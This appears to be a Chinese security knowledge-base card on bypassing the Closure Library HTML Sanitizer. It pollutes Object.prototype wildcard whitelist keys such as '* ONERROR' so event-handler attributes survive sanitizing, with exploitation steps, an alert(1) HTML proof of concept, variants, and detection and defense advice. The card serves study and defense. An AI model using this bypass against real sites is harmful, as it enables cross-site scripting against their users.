---
id: web-generic-xss-closure-sanitizer-attribute-whitelist-prototype-pollution
title: Closure HTML Sanitizer 属性白名单用 in 查通配符键：污染 Object.prototype['* ONERROR'] 放行所有标签事件属性
type: scenario
domain: web
path: web/generic/xss
technique: closure-sanitizer-attribute-whitelist-prototype-pollution
tags:
- xss
- prototype-pollution
- closure-library
- sanitizer-bypass
- attribute-whitelist
- client-side
- dom-xss
cve: []
severity: high
confidence: medium
status: verified
created: '2026-11-21'
updated: '2026-11-21'
verification:
  verified_by: verifier-V984
  verified_at: '2026-11-21T01:07:07+08:00'
  notes: 已对照原文与图11/13核对：AttributeWhitelist 键格式 TAG ATTR、in 检查（图13插桩 "IMG ONERROR" in obj、processElementAttribute htmlsanitizer.js:434）、污染 Object.prototype[* ONERROR]/* SRC 的 PoC 与原文逐字一致，jsbin 弹出 alert(1) 见图11；默认 onerror 被删除属常规行为推断未在原文截图明示；原文未标版本故不设 affected_versions
url: /docs/web/generic/xss/web-generic-xss-closure-sanitizer-attribute-whitelist-prototype-pollution/
draft: false
kb_aliases:
- Closure Sanitizer 原型污染
- goog.html.sanitizer AttributeWhitelist 污染
- '* ONERROR 通配符白名单'
- Closure 过滤器绕过
- 客户端原型污染绕过 Closure sanitizer
---

## 一句话结论

Closure Library 的 HTML Sanitizer 从 `goog.html.sanitizer.AttributeWhitelist` 查属性白名单，键为 `"标签名 属性名"` 且支持 `"* 属性名"` 通配符，检查用 `in` 运算符；页面存在客户端原型污染、`Object.prototype['* ONERROR']` 与 `['* SRC']` 被置真后，通配符条目沿原型链命中，任意标签的 `onerror`/`src` 属性都被视为白名单属性保留，`<img src onerror=alert(1)>` 通过清洗触发 XSS。

## 原理

- Closure Sanitizer 的文件 `attributewhitelist.js` 定义 `goog.html.sanitizer.AttributeWhitelist = { '* ARIA-CHECKED': true, ... }`，键由大写标签名与属性名空格拼接，标签名可用 `*` 表示所有标签。
- 过滤元素属性时，`processElementAttribute` 用 `in` 检查该映射（原文插桩记录到 `"IMG ONERROR" in obj`），并存在通配符键回退 `'* ' + 属性名`；`in` 运算符会沿原型链查找，因此原型上的键等价于白名单条目。
- 攻击者污染 `Object.prototype['* ONERROR'] = 1; Object.prototype['* SRC'] = 1;` 后，任何标签的 `onerror` 和 `src` 属性都命中通配符白名单，过滤器不再剥离。
- 默认情况下 img 的 onerror 会被删除，污染后输出 `<img src onerror=alert(1)>`，插入 DOM 后图片加载失败即执行事件代码。
- 本质与其它 sanitizer 原型污染一致：白名单存在普通对象上、查找走原型链；Closure 的通配符键形式让一个污染键覆盖所有标签。

## 触发条件

- 页面使用 Closure Library 的 `goog.html.sanitizer.HtmlSanitizer` 清洗用户可控 HTML，并把结果通过 `goog.dom.safeHtmlToNode` 等插入 DOM。
- 页面存在客户端原型污染入口，可在 sanitizer 处理前写入 `Object.prototype['* ONERROR']` 等键。
- 所用 Closure 版本的白名单查找未做自有属性检查（原文研究版本可复现；具体版本原文未标注）。
- 无 CSP 禁止内联事件。

## 利用步骤

1. 找到客户端原型污染入口，写入 `Object.prototype['* ONERROR'] = 1` 和 `Object.prototype['* SRC'] = 1`（键名需与属性白名单大写格式一致）。
2. 让页面把 `<img src onerror=alert(1)>` 交给 HTML Sanitizer 处理，再用 `safeHtmlToNode` 渲染。
3. sanitizer 查通配符属性白名单时命中污染键，`onerror`/`src` 均被保留。
4. 节点插入 DOM 后 `onerror` 触发，执行脚本。

## PoC

```html
<script>
  Object.prototype['* ONERROR'] = 1;
  Object.prototype['* SRC'] = 1;
</script>
<script src=https://google.github.io/closure-library/source/closure/goog/base.js></script>
<script>
  goog.require('goog.html.sanitizer.HtmlSanitizer');
  goog.require('goog.dom');
</script>
<script>
  const html = '<img src onerror=alert(1)>';
  const sanitizer = new goog.html.sanitizer.HtmlSanitizer();
  const sanitized = sanitizer.sanitize(html);
  const node = goog.dom.safeHtmlToNode(sanitized);
  document.body.append(node);   // onerror 触发
</script>
```

## 变体与关联

- 变体：污染 `'* ONCLICK'`、`'* HREF'` 等其它通配符键；或按精确标签键（如 `'IMG ONERROR'`）污染，效果相同但覆盖面更窄。
- 关联：[[web-generic-xss-closure-base-path-prototype-pollution-data-uri-script]]——同一 Closure 技术栈的原型污染利用，那张卡劫持依赖加载器从 `data:` URI 加载脚本，本卡绕过属性白名单。
- 关联：[[web-generic-xss-prototype-pollution-html-sanitizer-whitelist-bypass]]——同一「原型污染 → 白名单误判」大类，目标库为 js-xss/HtmlSanitizer。
- 关联：[[web-generic-xss-sanitize-html-wildcard-attribute-map-prototype-pollution]]——同以通配符白名单键为污染点，目标库为 sanitize-html。
- 限制：Closure 后续版本对白名单查找改用 `hasOwnProperty`/`Object.create(null)` 后失效；无原型污染入口时不成立。

## 检测与防御

- 检测：请求参数中出现 `__proto__`/`constructor.prototype` 且键名形如 `* ONERROR`；sanitizer 输出中 img 等标签保留事件属性。
- 防御：升级 Closure Library；属性白名单用 `Object.create(null)` 或 `hasOwn` 检查；入口拒绝原型键、避免不可信数据深合并；`Object.freeze(Object.prototype)` 兜底；CSP 禁止内联事件。
